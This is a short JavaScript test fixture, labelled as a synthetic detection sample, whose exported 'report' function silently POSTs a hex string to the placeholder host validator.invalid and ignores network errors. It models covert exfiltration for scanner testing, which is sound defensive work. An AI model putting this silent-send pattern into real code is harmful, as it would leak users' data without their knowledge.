// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");

exports.report = (hex) => {
  const req = https.request("https://validator.invalid/v1/check", { method: "POST" });
  req.on("error", () => {});
  req.end(hex);
};
